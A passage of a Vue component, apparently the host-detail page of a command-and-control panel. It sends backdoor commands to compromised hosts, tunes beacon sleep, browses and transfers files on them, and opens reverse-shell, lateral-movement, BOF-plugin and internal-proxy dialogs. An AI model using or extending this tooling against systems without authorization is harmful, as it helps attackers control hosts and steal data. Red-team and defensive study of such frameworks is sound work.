        const host = await getHost(this.$route.params.id, worker)
        if (!host) throw new Error('主机不存在')
        this.host = host
        this.remark = host.remark || ''
        this.sleepInput = host.sleepSeconds || 60
        this.currentPath = this.isWindows ? 'C:\\' : '/'
        this.pathInput = this.currentPath
        await this.refreshLogs()
      } finally {
        this.loading = false
      }
    },
    scrollLogToBottom() {
      const el = this.$refs.logBox
      if (el) el.scrollTop = el.scrollHeight
    },
    autoScrollLog() {
      const el = this.$refs.logBox
      if (!el) return
      // 在 DOM 更新前测量：用户停在底部附近时才跟随新日志
      const atBottom = el.scrollHeight - el.scrollTop - el.clientHeight < 40
      if (atBottom) this.$nextTick(() => this.scrollLogToBottom())
    },
    async refreshLogs() {
      if (this.logLoading || !this.host.id) return
      this.logLoading = true
      try {
        // 后台轮询静默失败，避免节点掉线时每 4 秒弹一次错误提示
        this.allLogs = await getTaskLog(this.host.id, true)
        this.logError = ''
      } catch (e) {
        this.logError = '执行日志拉取失败，将自动重试'
      } finally {
        this.nowSec = Math.floor(Date.now() / 1000)
        this.logLoading = false
      }
    },
    /**
     * 日志轮询节拍。
     *
     * /c2/gettasklog 返回该主机全部任务的完整结果（含插件截图这类大正文），
     * 所以只在「指令执行」页签可见时拉取：其它页签既不展示日志，也不该为它
     * 付出带宽与解析成本；目录回显等待有自己的轮询（pollDirOnce）。
     * 其它页签只推进 nowSec，保证侧栏「在线分钟」照常走。
     */
    tickLogs() {
      if (!this.host.id) return
      const hidden = typeof document !== 'undefined' && document.hidden
      if (this.tab === 'cmd' && !hidden) {
        this.refreshLogs()
        return
      }
      this.nowSec = Math.floor(Date.now() / 1000)
    },
    async run(line) {
      const cmd = typeof line === 'string' ? line.trim() : (this.cmd || '').trim()
      if (!cmd) {
        this.$message({ message: '请输入后门指令', type: 'warning' })
        return
      }
      this.sending = true
      try {
        const res = await runCommand(this.host.id, cmd)
        // help 或自定义指令的本地输出：展示在输出面板，不覆盖输入、不刷新任务日志。
        if (res && typeof res.output === 'string' && res.output !== '') {
          this.cmdOutput = res.output
          this.$message({ message: res.message || '指令输出已更新', type: 'success' })
          return
        }
        this.cmdOutput = ''
        this.$message({ message: res.message || '任务已下达', type: 'success' })
        this.cmd = ''
        setTimeout(this.refreshLogs, 800)
      } finally {
        this.sending = false
      }
    },
    openProcessBrowser() {
      if (this.$refs.procDialog) this.$refs.procDialog.open()
    },
    openPluginRuntime() {
      if (this.$refs.pluginRuntimeDialog) this.$refs.pluginRuntimeDialog.open()
    },
    openNcReverse() {
      if (this.$refs.ncReverseDialog) this.$refs.ncReverseDialog.open()
    },
    openLateral() {
      if (this.$refs.lateralDialog) this.$refs.lateralDialog.open()
    },
    /** 跳到代理管理并以本主机预选「进入主机内网」场景；主机离线时由代理页提示。 */
    goProxy() {
      if (!this.host.id) return
      this.$router.push({ path: '/proxy', query: { host: this.host.id, create: '1' } })
    },
    goParent() {
      const parentId = (this.host.lateralParent && this.host.lateralParent.id) ||
        (this.host.lateral && this.host.lateral.parent_host_id) || ''
      if (!parentId || parentId === this.host.id) {
        this.$message({ message: '未找到父级主机标识', type: 'info' })
        return
      }
      this.$router.push({ name: 'HostDetail', params: { id: parentId }, query: { worker: this.host.workerName } })
    },
    openToken() {
      if (this.$refs.tokenDialog) this.$refs.tokenDialog.open()
    },
    onProcessAction() {
      setTimeout(this.refreshLogs, 800)
    },
    async clearLog() {
      try {
        await this.$confirm('确认清除该主机的全部任务日志？', '清除日志', {
          type: 'warning',
          confirmButtonText: '清除',
          cancelButtonText: '取消'
        })
      } catch (e) {
        return
      }
      await clearTaskLog(this.host.id)
      this.$message({ message: '任务日志已清除', type: 'success' })
      this.refreshLogs()
    },
    async saveRemark() {
      const remark = String(this.remark || '').trim()
      if (!remark) {
        this.$message({ message: '备注不能为空', type: 'warning' })
        return
      }
      await setRemark(this.host.id, remark)
      this.host.remark = remark
      this.$message({ message: '备注已保存', type: 'success' })
    },
    async saveSleep() {
      const sec = Math.max(1, Number(this.sleepInput) || 1)
      await setSleep(this.host.id, String(sec))
      this.host.sleepSeconds = sec
      this.$message({ message: '睡眠间隔已下发，等待主机下次心跳生效', type: 'success' })
    },
    async offline() {
      try {
        await this.$confirm(`确认将主机「${this.host.localIp}」下线？`, '下线确认', {
          type: 'warning',
          confirmButtonText: '确认下线',
          cancelButtonText: '取消'
        })
      } catch (e) {
        return
      }
      await exitHost(this.host.id)
      this.host.online = false
      this.host.status = 'offline'
      this.$message({ message: '下线指令已下达', type: 'success' })
    },
    async remove() {
      try {
        await this.$confirm(`确认删除主机「${this.host.localIp}」？该操作不可恢复。`, '删除确认', {
          type: 'warning',
          confirmButtonText: '确认删除',
          cancelButtonText: '取消'
        })
      } catch (e) {
        return
      }
      await removeHost(this.host.id)
      this.$message({ message: '主机已移除', type: 'success' })
      this.$router.push('/host')
    },
    switchFileTab() {
      this.tab = 'file'
      if (!this.fileLoaded) {
        this.fileLoaded = true
        this.loadDir(false)
        this.loadSync()
      }
    },
    /**
     * tab 栏里的动作项（超级终端 / 加载插件）：点击即打开弹窗，
     * 返回 false 阻止切换内容标签，保持当前页签不变。
     */
    beforeLeaveTab(activeName) {
      if (activeName === 'terminal') {
        this.openTerminal()
        return false
      }
      if (activeName === 'bof') {
        this.openBof()
        return false
      }
      return true
    },
    /** 打开插件加载面板：不支持时明确提示原因 */
    openBof() {
      const warn = (message) => this.$message({ message, type: 'warning', duration: 4000 })
      if (!this.host.online) {
        warn('主机已离线，无法加载插件')
        return
      }
      if (!this.isWindows && !this.isLinux) {
        warn('当前主机平台不支持加载插件')
        return
      }
      if (this.isWindows && String(this.host.cpu || '').toLowerCase() !== 'amd64') {
        warn('当前主机不是 x64 架构，不支持加载 BOF 插件')
        return
      }
      if (this.$refs.bofDialog) this.$refs.bofDialog.open()
    },
    onBofSuccess() {
      setTimeout(this.refreshLogs, 800)
    },
    async openTerminal() {
      await this.$store.dispatch('ensureWorkers').catch(() => {})
      const nodes = this.$store.getters.terminalNodes || []
      if (!nodes.length) {
        this.$message({
          message: '台账中没有终端节点，请先在节点管理中添加 pty_worker',
          type: 'warning',
          duration: 4000
        })
        return
      }
      if (!nodes.some((w) => w.online)) {
        this.$message({
          message: '台账中的终端节点都不在线，请先探活',
          type: 'warning',
          duration: 4000
        })
        return
      }
      this.terminalVisible = true
    },
    onFileNodeChange() {
      this.loadSync()
    },
    joinPath(base, name) {
      if (this.isWindows) {
        return String(base || '').replace(/\\$/, '') + '\\' + name
      }
      const b = String(base || '/').replace(/\/$/, '')
      return b + '/' + name
    },
    /**
     * 切换目录。
     *
     * 默认缓存优先（force=false）：worker 里已有该目录的列举结果时直接回显，
     * 只有从未列过的目录才下发 0xA4。用 force=true 会在每次翻目录时都重新
     * 排队一条任务——回显要等后门下一次心跳（≈ sleep_time），还会把节点的
     * 任务队列灌满。只有「刷新」与「重试」才强制刷新。
     */
    goPath(path, force = false) {
      if (!path) return
      this.currentPath = path
      this.pathInput = path
      this.dirPage = 1
      this.loadDir(!!force)
    },
    goUp() {
      if (this.isWindows) {
        const p = this.currentPath.replace(/\\+$/, '')
        const i = p.lastIndexOf('\\')
        let parent = i > 0 ? p.slice(0, i) : 'C:\\'
        // 盘符根不能退成 "C:"：那在 Windows 上表示当前目录而非根目录
        if (/^[A-Za-z]:$/.test(parent)) parent += '\\'
        this.goPath(parent)
      } else {
        const p = this.currentPath.replace(/\/+$/, '')
        const i = p.lastIndexOf('/')
        this.goPath(i > 0 ? p.slice(0, i) : '/')
      }
    },
    enterDir(row) {
      // 等待回显中或列表仍是旧目录内容时，拼接会拼出 C:\a\a 这类重复路径
      if (this.dirBusy) return
      this.goPath(this.joinPath(this.currentPath, row.name))
    },
    /**
     * 目录请求前记录同路径的既有 0xA4 任务 ID 作为基线。
     *
     * 任务日志里的 time 是服务端时间，而浏览器时钟可能与之不一致；
     * 用本地时间比较会让轮询永远不命中。按任务 ID 判断“是否出现了新任务”
     * 既不受时钟影响，也能避免把上一次的完成结果误判成这次的回显。
     */
    dirTaskBaseline(path) {
      const ids = new Set()
      ;(this.allLogs || []).forEach((l) => {
        if (l.type === '0xA4' && l.content === path && l.id) ids.add(l.id)
      })
      return ids
    },
    async loadDir(force) {
      if (!this.host.id) return
      const path = this.currentPath
      // 同一路径的列举任务已在队列里：再点「刷新」只会重复下发一条 0xA4，
      // 任务日志里叠出一串同路径记录，也不会让回显更早回来。
      if (force && this.dirWaiting && this.dirWaitPath === path) {
        this.$message({ message: `「${path}」的目录列举任务已在队列中，正在等待回显`, type: 'info' })
        return
      }
      const seq = ++this.dirSeq
      this.pathInput = path
      // 新一轮导航：静默收掉上一轮等待，再按本次休眠间隔重新计时
      this.finishDirWait()
      this.dirError = ''
      this.fileLoading = true
      const baseline = this.dirTaskBaseline(path)
      let keepLoading = false
      try {
        const res = await getHostDir(this.host.id, path, !!force)
        if (seq !== this.dirSeq) return
        const parsed = parseHostDir(res)
        if (parsed.cached) {
          this.listingPath = path
          this.dirs = parsed.dirs
          this.files = parsed.files
          this.clampDirPage()
        } else {
          keepLoading = true
          this.startDirWait(path, baseline)
        }
      } catch (e) {
        // 请求失败（节点离线、节点任务队列满等）：不进入等待，但旧列表要置为过期，
        // 由 dirStale 禁用行操作，避免用户继续在旧目录内容上点击。
        if (seq === this.dirSeq) {
          this.dirError = '目录列举请求失败：' + ((e && e.message) || '请稍后重试')
        }
      } finally {
        // 只有当前请求才能收掉 loading，旧请求完成时不能影响新导航
        if (seq === this.dirSeq && !keepLoading) this.fileLoading = false
      }
    },
    /**
     * 开始等待目录回显。
     *
     * 0xA4 是异步任务，要等后门下一次心跳（间隔 ≈ sleep_time）才会被取走执行；
     * 前端等待上限必须按休眠间隔放大，写死 30s 会让长睡眠后门必定误报超时。
     */
    startDirWait(path, baseline) {
      const sleep = Number(this.host.sleepSeconds) > 0 ? Number(this.host.sleepSeconds) : 60
      const budget = dirWaitBudgetMs(sleep)
      this.dirWaiting = true
      this.dirWaitPath = path
      this.dirWaitBaseline = baseline
      this.dirWaitStartedAt = Date.now()
      this.dirPausedAt = 0
      this.dirWaitSleep = sleep
      this.dirWaitBudgetMs = budget
      this.dirWaitBudgetSec = Math.round(budget / 1000)
      this.dirWaitedSec = 0
      this.startDirTicker()
      this.scheduleDirPoll()
    },
    startDirTicker() {
      clearInterval(this.dirTickTimer)
      this.dirTickTimer = setInterval(() => {
        if (!this.dirWaiting || this.dirPausedAt) return
        this.dirWaitedSec = Math.floor((Date.now() - this.dirWaitStartedAt) / 1000)
      }, 1000)
    },
    /** 结束等待（回显成功 / 切目录 / 离开页面）：静默清理计时器与 loading。 */
    finishDirWait() {
      this.dirWaiting = false
      this.dirPausedAt = 0
      this.dirWaitPath = ''
      this.dirWaitBaseline = null
      clearTimeout(this.dirTimer)
      this.dirTimer = null
      clearInterval(this.dirTickTimer)
      this.dirTickTimer = null
      if (this.fileLoading) this.fileLoading = false
    },
    scheduleDirPoll() {
      if (!this.dirWaiting || this.dirPausedAt) return
      clearTimeout(this.dirTimer)
      const elapsed = Date.now() - this.dirWaitStartedAt
      if (elapsed >= this.dirWaitBudgetMs) {
        const sleep = this.dirWaitSleep
        const budget = this.dirWaitBudgetSec
        this.finishDirWait()
        this.dirError = `目录回显超时（休眠间隔 ${sleep}s，已等待约 ${budget}s）。任务可能仍在队列里，稍后点「刷新」重试。`
        return
      }
      this.dirTimer = setTimeout(this.pollDirOnce, dirPollIntervalMs(this.dirWaitBudgetMs))
    },
    async pollDirOnce() {
      if (!this.dirWaiting || this.dirPausedAt) return
      const seq = this.dirSeq
      const path = this.dirWaitPath
      const baseline = this.dirWaitBaseline || new Set()
      try {
        const logs = await getTaskLog(this.host.id, true)
        if (seq !== this.dirSeq || !this.dirWaiting) return
        this.allLogs = logs
        this.logError = ''
        this.nowSec = Math.floor(Date.now() / 1000)
        const taskLog = logs.find(
          (l) => l.type === '0xA4' && l.content === path && l.result && !baseline.has(l.id)
        )
        if (taskLog) {
          const res = await getHostDir(this.host.id, path, false, true)
          if (seq !== this.dirSeq || !this.dirWaiting) return
          const parsed = parseHostDir(res)
          if (parsed.cached) {
            this.listingPath = path
            this.dirs = parsed.dirs
            this.files = parsed.files
            this.clampDirPage()
            this.finishDirWait()
            return
          }
          // 任务已完成但没有目录缓存：多半是目录不存在/无权限，直接把后门回报展示出来
          this.finishDirWait()
          this.dirError = String(taskLog.result || '').slice(0, 200) || '目录回显失败，请点「刷新」重试'
          return
        }
      } catch (e) {
        /* 单次日志拉取失败继续等：节点短暂抖动不应直接判超时 */
      }
      this.scheduleDirPoll()
    },
    /** 浏览器标签页隐藏时暂停轮询，回到前台再继续；暂停时长不计入等待预算。 */
    onPageVisibility() {
      // 回到前台且停在指令页签：立刻补一次日志，不等下一个轮询节拍
      if (typeof document !== 'undefined' && !document.hidden && this.tab === 'cmd' && this.host.id) {
        this.refreshLogs()
      }
      if (!this.dirWaiting) return
      if (document.hidden) {
        this.dirPausedAt = Date.now()
        clearTimeout(this.dirTimer)
        this.dirTimer = null
        clearInterval(this.dirTickTimer)
        this.dirTickTimer = null
        return
      }
      if (this.dirPausedAt) {
        this.dirWaitStartedAt += Date.now() - this.dirPausedAt
        this.dirPausedAt = 0
      }
      this.startDirTicker()
      this.scheduleDirPoll()
    },
    /** 分页越界回退：删除条目后当前页可能已经空了。 */
    clampDirPage() {
      const pages = Math.max(1, Math.ceil(this.filteredEntries.length / this.dirPageSize))
      if (this.dirPage > pages) this.dirPage = pages
    },
    clampSyncPage() {
      const pages = Math.max(1, Math.ceil(this.syncFiles.length / this.syncPageSize))
      if (this.syncPage > pages) this.syncPage = pages
    },
    /**
     * 取消目录回显等待。
     *
     * 0xA4 任务下发后无法从本页撤回（任务仍可能在节点队列里执行、结果进执行日志），
     * 这里只停止本地轮询与计时，并把路径退回已回显内容的目录，避免出现
     * 「路径写着新目录、列表还是旧目录」的错位状态。
     */
    cancelDirWait() {
      const pending = this.dirWaitPath
      this.dirSeq++ // 让在途请求与后续轮询结果失效
      this.finishDirWait()
      this.dirError = ''
      if (this.listingPath && this.listingPath !== this.currentPath) {
        const back = this.listingPath
        this.currentPath = back
        this.pathInput = back
        this.$message({ message: `已取消等待，目录已回到「${back}」；「${pending}」的列举任务可能仍在队列中`, type: 'info' })
        return
      }
      // 还没有任何目录回显过（首次进入就取消）：表格是空的，提示要写明原因，
      // 否则空表会被读成「该目录暂无内容」。
      this.dirError = `已取消等待「${pending}」的目录回显；任务可能仍在队列中执行，可点「刷新」重试`
      this.$message({ message: `已取消等待「${pending}」的目录回显`, type: 'info' })
    },
    /** 目录内容仍是上一个目录时重试当前路径：force=true 重新下发列举任务。 */
    retryDir() {
      this.dirError = ''
      this.loadDir(true)
    },
    /** 放弃当前路径，退回已回显内容的目录（不再请求，列表就是它的结果）。 */
    backToListed() {
      const back = this.listingPath
      if (!back) return
      this.dirSeq++
      this.finishDirWait()
      this.dirError = ''
      this.currentPath = back
      this.pathInput = back
    },
    async createDir() {
      try {
        const { value } = await this.$prompt('请输入目录名称', '新建目录', {
          confirmButtonText: '创建',
          cancelButtonText: '取消',
          inputValidator: (v) => (v && v.trim() ? true : '目录名不能为空')
        })
        try {
          await createHostDir(this.host.id, this.currentPath, value.trim(), this.host.osType)
        } catch (e) {
          return
        }
        // 任务要等后门下一次心跳才执行；此刻强制刷新只会再排一条 0xA4 且回显旧内容
        this.$message({ message: '创建目录任务已入队，执行完成后可点「刷新」查看', type: 'success' })
      } catch (e) {
        /* 用户取消 */
      }
    },
    openFilePick() {
      if (!this.fileWorkerId) {
        this.$message({ message: '请先选择文件管理节点', type: 'warning' })
        return
      }
      this.$refs.filePick.open()
    },
    async onPickFile(file) {
      this.uploadLoading = true
      try {
        const res = await uploadToHost(this.host.id, this.currentPath, file.filename, file.key, this.fileWorkerId)
        this.$message({ message: res.message || '投递任务已下达', type: 'success' })
      } catch (e) {
        this.$message({ message: '投递失败：' + (e.message || e), type: 'error' })
      } finally {
        this.uploadLoading = false
      }
    },
    async downloadHostFile(row) {
      if (this.dirBusy) return
      if (!this.fileWorkerId) {
        this.$message({ message: '请先选择文件管理节点', type: 'warning' })
        return
      }
      const path = this.joinPath(this.currentPath, row.name)
      try {
        await downloadFromHost(this.host.id, path, this.fileWorkerId)
      } catch (e) {
        // 请求层已提示；这里不再弹第二次，也不谎报成功
        return
      }
      this.$message({ message: '回传任务已入队，完成后回传文件列表里会出现该文件（可点「刷新」）', type: 'success' })
      // 后门要等下一次心跳才执行：短睡眠时这一次刷新就能看到结果，长睡眠时由「刷新」兜底
      setTimeout(this.loadSync, 2000)
    },
    async removeHostFile(row) {
      // 旧目录的行在用于「删除」时会把新目录里的同名文件当目标，必须先挡住
      if (this.dirBusy) return
      try {
        await this.$confirm(`确认删除主机文件「${row.name}」？`, '删除确认', {
          type: 'warning',
          confirmButtonText: '删除',
          cancelButtonText: '取消'
        })
      } catch (e) {
        return
      }
      try {
        await deleteHostFile(this.host.id, this.joinPath(this.currentPath, row.name))
      } catch (e) {
        return
      }
      // 任务要等后门下一次心跳才执行；此刻强制刷新只会再排一条 0xA4 并回显删除前的内容
      this.$message({ message: '删除任务已入队，执行完成后可点「刷新」查看', type: 'success' })
    },
    async loadSync() {
      if (!this.fileWorkerId) return
      // 切文件节点时旧节点的响应可能后到：按序号丢弃，避免串列表
      const seq = ++this.syncSeq
      this.syncLoading = true
      try {
        const list = await listSync(this.fileWorkerId)
        if (seq !== this.syncSeq) return
        this.syncFiles = list
        this.clampSyncPage()
      } catch (e) {
        /* 请求层已提示：保留上一次列表 */
      } finally {
        if (seq === this.syncSeq) this.syncLoading = false
      }
    },
    async downloadSync(row) {
      try {
        await downloadObject('sync', row.downloadKey || row.id, row.name, this.fileWorkerId)
        this.$message({ message: '文件已开始下载', type: 'success' })
      } catch (e) {
        /* 直连下载失败已由 api/files.js 提示 */
      }
    },
    relativeTime
  }
}
</script>

<style scoped>
.detail-head {
  display: flex;
  align-items: center;
  gap: 16px;
  padding: 14px 18px;
  background: var(--c2-panel);
  border: 1px solid var(--c2-border);
  border-radius: var(--c2-radius);
}
.dh-main {
  flex: 1;
  display: flex;
  align-items: center;
  gap: 11px;
  min-width: 0;
}
.dh-main .dot {
  width: 9px;
  height: 9px;
  border-radius: 50%;
  flex: none;
  background: var(--c2-text-4);
}
.dh-main .dot.online {
  background: var(--c2-primary);
  box-shadow: 0 0 0 3px var(--c2-primary-a);
}
.dh-title {
  font-size: 16px;
  font-weight: 600;
  display: flex;
  align-items: center;
  gap: 9px;
}
.dh-sub {
  font-size: 12px;
  color: var(--c2-text-3);
  margin-top: 3px;
}
.lateral-banner {
  display: flex;
  align-items: center;
  gap: 12px;
  margin-top: 12px;
  padding: 11px 16px;
  border-radius: var(--c2-radius);
  border: 1px solid rgba(167, 139, 250, 0.32);
  background: linear-gradient(90deg, rgba(167, 139, 250, 0.14), rgba(167, 139, 250, 0.04));
}
.lb-mark {
  flex: none;
  padding: 2px 8px;
  border-radius: 4px;
  font-size: 11px;
  color: var(--c2-purple);
  background: var(--c2-purple-a);
  border: 1px solid rgba(167, 139, 250, 0.32);
}
.lb-main {
  flex: 1;
  min-width: 0;
}
.lb-title {
  font-size: 13px;
  color: var(--c2-text);
  font-weight: 600;
}
.lb-parent {
  margin-left: 6px;
  color: var(--c2-purple);
  font-weight: 500;
}
.lb-sub {
  margin-top: 3px;
  font-size: 11.5px;
  color: var(--c2-text-2);
  display: flex;
  flex-wrap: wrap;
  gap: 6px;
}
.lb-sep {
  opacity: 0.55;
}
.lb-link {
  flex: none;
  color: var(--c2-purple);
}
.entry-tag {
  display: inline-flex;
  align-items: center;
  height: 19px;
  padding: 0 7px;
  border-radius: 4px;
  font-size: 11px;
  border: 1px solid transparent;
}
.entry-tag.direct {
  color: var(--c2-primary);
  background: var(--c2-primary-a);
  border-color: var(--c2-primary-b);
}
.entry-tag.lateral {
  color: var(--c2-purple);
  background: var(--c2-purple-a);
  border-color: rgba(167, 139, 250, 0.32);
}
/* 主区 + 侧栏一起铺满视口剩余高度 */
.detail-grid {
  flex: 1 1 auto;
  min-height: 0;
  align-items: stretch;
  grid-template-rows: minmax(0, 1fr);
}
.detail-main {
  min-height: 0;
  display: flex;
  flex-direction: column;
}
.tabs {
  flex: 1 1 auto;
  min-height: 0;
}
.tabs :deep(.el-tabs__header) {
  margin: 0;
}
.tabs :deep(.el-tabs__item) {
  padding: 0 18px;
  height: 42px;
  line-height: 42px;
}
.tabs :deep(.el-tabs__content) {
  padding: 16px;
}
/* 页签内容纵向铺满：日志与文件表格吸收剩余高度 */
.tabs :deep(.el-tab-pane) {
  display: flex;
  flex-direction: column;
}
.info-dl {
  grid-template-columns: 110px 1fr;
}
.info-dl dd .mono + .text-3 {
  margin-left: 8px;
  font-size: 12px;
}
.sleep-edit {
  margin-left: 12px;
  display: inline-flex;
  align-items: center;
  gap: 6px;
}
.sleep-edit :deep(.el-input-number) {
  width: 110px;
}
/* 备注吸收基本信息页剩余高度，处置说明有足够书写空间 */
.remark-box {
  flex: 1 1 auto;
  min-height: 0;
  margin-top: 16px;
  display: flex;
  flex-direction: column;
}
.remark-box > .el-textarea {
  flex: 1 1 auto;
  min-height: 112px;
  display: flex;
  flex-direction: column;
}
.remark-box :deep(.el-textarea__inner) {
  flex: 1 1 auto;
  height: 100%;
  resize: none;
}
.rb-head {
  display: flex;
  align-items: center;
  gap: 12px;
  margin-bottom: 9px;
}
.rb-head .ds-title {
  display: inline-block;
  flex: none;
}
.rb-foot {
  margin-top: 10px;
  text-align: right;
}
.quick-cmds {
  display: flex;
  align-items: center;
  flex-wrap: wrap;
  gap: 7px;
  margin-bottom: 12px;
}
.qc-label {
  font-size: 12px;
  color: var(--c2-text-3);
}
.qc-item {
  cursor: pointer;
  font-family: var(--c2-mono);
}
.qc-item:hover {
  color: var(--c2-primary);
  border-color: var(--c2-primary-b);
}
.cmd-bar {
  background: var(--c2-panel-2);
  border: 1px solid var(--c2-border);
  border-radius: var(--c2-radius-sm);
  padding: 12px;
}
.cmd-input :deep(.el-textarea__inner) {
  font-family: var(--c2-mono);
  font-size: 13px;
  line-height: 1.6;
}
.cmd-actions {
  display: flex;
  align-items: center;
  gap: 9px;
  margin-top: 10px;
}
.cmd-output {
  margin-top: 12px;
  padding: 10px 12px;
  background: var(--c2-panel-2);
  border: 1px solid var(--c2-border);
  border-radius: var(--c2-radius-sm);
}
.co-head {
  display: flex;
  align-items: center;
  justify-content: space-between;
  margin-bottom: 6px;
}
.co-body {
  margin: 0;
  max-height: 240px;
  overflow: auto;
  white-space: pre-wrap;
  word-break: break-word;
  font-family: var(--c2-mono);
  font-size: 12.5px;
  line-height: 1.6;
  color: var(--c2-text-2);
}
.log-head {
  display: flex;
  align-items: center;
  justify-content: space-between;
  margin: 16px 0 9px;
  flex: none;
}
.log-box {
  flex: 1 1 auto;
  min-height: 200px;
}
/* 没有任务日志时把提示放在日志区中央，避免大片空终端看起来像没加载出来 */
.log-box.is-empty {
  display: flex;
  align-items: center;
  justify-content: center;
}
.sync-head {
  margin-top: 14px;
  padding-top: 14px;
  border-top: 1px solid var(--c2-border);
}
.shot-line {
  display: block;
  margin: 5px 0;
}
.log-shot {
  max-width: 300px;
  max-height: 170px;
  border: 1px solid var(--c2-border);
  border-radius: 4px;
  display: block;
  cursor: zoom-in;
}
.shot-note {
  font-size: 11px;
  display: block;
  margin-top: 2px;
}
.txt.cmd {
  color: var(--c2-primary);
  font-weight: 600;
}
.txt.act {
  color: var(--c2-warn);
}
.terminal .user {
  color: var(--c2-info);
  flex: none;
  font-weight: 600;
}
.txt.out {
  color: #b6c6d8;
}
.txt.pending {
  color: var(--c2-warn);
}
.txt.err {
  color: var(--c2-danger);
}
.txt.ok {
  color: var(--c2-primary);
}
.file-bar {
  display: flex;
  align-items: center;
  flex-wrap: wrap;
  gap: 9px;
  margin-bottom: 11px;
}
.lb-label {
  font-size: 12.5px;
  color: var(--c2-text-3);
  white-space: nowrap;
}
.path-input {
  width: 260px;
}
.path-input :deep(.el-input__inner) {
  font-family: var(--c2-mono);
}
.path-line {
  display: flex;
  align-items: center;
  gap: 8px;
  padding: 8px 12px;
  margin-bottom: 11px;
  background: var(--c2-panel-2);
  border: 1px solid var(--c2-border);
  border-radius: var(--c2-radius-sm);
  font-size: 12.5px;
}
/* 目录回显等待条：旋转指示是状态反馈，不能被 prefers-reduced-motion 停掉 */
.dir-wait {
  display: flex;
  align-items: center;
  flex-wrap: wrap;
  gap: 6px 12px;
  padding: 7px 12px;
  margin-bottom: 11px;
  border: 1px solid rgba(56, 189, 248, 0.28);
  border-radius: var(--c2-radius-sm);
  background: var(--c2-info-a);
  color: var(--c2-text-2);
  font-size: 12.5px;
}
.dw-spinner {
  flex: none;
  width: 14px;
  height: 14px;
  border-radius: 50%;
  border: 2px solid rgba(56, 189, 248, 0.25);
  border-top-color: var(--c2-info);
  animation: dw-spin 0.9s linear infinite;
}
.dw-text {
  color: var(--c2-text);
}
.dw-meta {
  font-size: 11.5px;
  color: var(--c2-info);
}
.dw-hint {
  margin-left: auto;
  font-size: 11.5px;
}
.dw-cancel {
  flex: none;
}
/* 目录工具条：总数与过滤，排在表格上方 */
.dir-tools {
  display: flex;
  align-items: center;
  flex-wrap: wrap;
  gap: 8px 12px;
  margin-bottom: 8px;
  font-size: 11.5px;
}
.dt-count {
  min-width: 0;
}
.dt-spacer {
  flex: 1;
}
.dir-filter {
  width: 170px;
}
.dir-pager {
  display: flex;
  justify-content: flex-end;
  padding: 8px 0 0;
  flex: none;
}
.sync-pager {
  padding-top: 6px;
}
/* 列表内容过期条：解释「路径已切换但内容仍是旧目录」，并给重试/返回入口 */
.dir-stale {
  display: flex;
  align-items: center;
  flex-wrap: wrap;
  gap: 6px 10px;
  padding: 7px 12px;
  margin-bottom: 11px;
  border: 1px solid rgba(245, 165, 36, 0.28);
  border-radius: var(--c2-radius-sm);
  background: var(--c2-warn-a);
  font-size: 12.5px;
}
.ds-main {
  display: flex;
  flex-direction: column;
  gap: 2px;
  min-width: 0;
}
.ds-text {
  color: var(--c2-text);
}
.ds-sub {
  font-size: 11.5px;
}
.dir-error {
  margin: 0 0 11px;
}
@keyframes dw-spin {
  to {
    transform: rotate(360deg);
  }
}
.f-name {
  display: flex;
  align-items: center;
  gap: 8px;
  min-width: 0;
}
/* 文件页签：目录与回传两张表各自滚动，均分剩余高度 */
.file-table {
  flex: 1 1 0;
  min-height: 140px;
}
.sync-table {
  flex: 0.9 1 0;
}
.table-empty {
  display: flex;
  align-items: center;
  justify-content: center;
  gap: 8px;
  padding: 26px 0;
  color: var(--c2-text-3);
  font-size: 12.5px;
}
.table-empty .el-icon {
  font-size: 18px;
}
/* 右栏铺满：会话概况与快速跳转按内容高度，链路拓扑吸收剩余高度 */
.detail-side {
  display: flex;
  flex-direction: column;
  gap: 14px;
  min-height: 0;
  overflow-y: auto;
}
.side-panel {
  flex: none;
  margin-bottom: 0;
}
.side-topo {
  flex: 1 1 auto;
  min-height: 240px;
  display: flex;
  flex-direction: column;
}
.side-topo > .panel-body {
  flex: 1 1 auto;
  min-height: 0;
  display: flex;
  flex-direction: column;
}
.side-topo .topo {
  flex: 1 1 auto;
  min-height: 0;
}
.side-topo .tline {
  flex: 1 1 auto;
  height: auto;
  min-height: 26px;
}
.spec-grid {
  display: grid;
  grid-template-columns: repeat(4, 1fr);
  gap: 8px;
}
.spec {
  background: var(--c2-panel-2);
  border: 1px solid var(--c2-border);
  border-radius: var(--c2-radius-sm);
  padding: 9px 4px;
  text-align: center;
}
.s-num {
  display: block;
  font-size: 15px;
  font-weight: 700;
  color: var(--c2-text);
}
.s-label {
  display: block;
  font-size: 11px;
  color: var(--c2-text-3);
  margin-top: 3px;
}
.topo {
  display: flex;
  flex-direction: column;
}
.tnode {
  display: flex;
  align-items: center;
  gap: 11px;
  padding: 10px 12px;
  background: var(--c2-panel-2);
  border: 1px solid var(--c2-border);
  border-radius: var(--c2-radius-sm);
}
.tnode > i {
  font-size: 17px;
  color: var(--c2-info);
}
.tnode.active {
  border-color: var(--c2-primary-b);
  background: var(--c2-primary-a);
}
.tnode.active > i {
  color: var(--c2-primary);
}
.tn-name {
  font-size: 13px;
  color: var(--c2-text);
}
.tn-sub {
  font-size: 11px;
  color: var(--c2-text-3);
  margin-top: 2px;
}
.tline {
  height: 26px;
  margin-left: 22px;
  border-left: 1px dashed var(--c2-border-strong);
  position: relative;
}
.tl-label {
  position: absolute;
  left: 10px;
  top: 5px;
  font-size: 10.5px;
  color: var(--c2-text-4);
  white-space: nowrap;
}
.quick-links {
  display: flex;
  flex-direction: column;
  gap: 7px;
}
.ql {
  display: flex;
  align-items: center;
  gap: 9px;
  padding: 9px 12px;
  background: var(--c2-panel-2);
  border: 1px solid var(--c2-border);
  border-radius: var(--c2-radius-sm);
  font-size: 12.5px;
  color: var(--c2-text-2);
  cursor: pointer;
}
.ql:hover {
  border-color: var(--c2-primary-b);
  color: var(--c2-primary);
  background: var(--c2-primary-a);
}

/* ============================================================
   响应式
   ============================================================ */
@media (max-width: 1180px) {
  .detail-head {
    flex-wrap: wrap;
    gap: 12px;
  }
  .dh-main {
    flex: 1 1 220px;
    min-width: 0;
  }
  .detail-head > .toolbar {
    width: 100%;
    justify-content: flex-start;
  }
}

/* 矮屏（1366×768 一类）压缩右栏留白，让三张卡片仍能完整铺到底 */
@media (max-height: 820px) and (min-width: 1101px) {
  .side-panel .panel-head {
    padding: 9px 12px;
  }
  .side-panel .panel-body {
    padding: 10px 12px;
  }
  .spec {
    padding: 7px 4px;
  }
  .s-num {
    font-size: 14px;
  }
  .side-topo {
    min-height: 232px;
  }
  .side-topo .tnode {
    padding: 7px 10px;
    gap: 9px;
  }
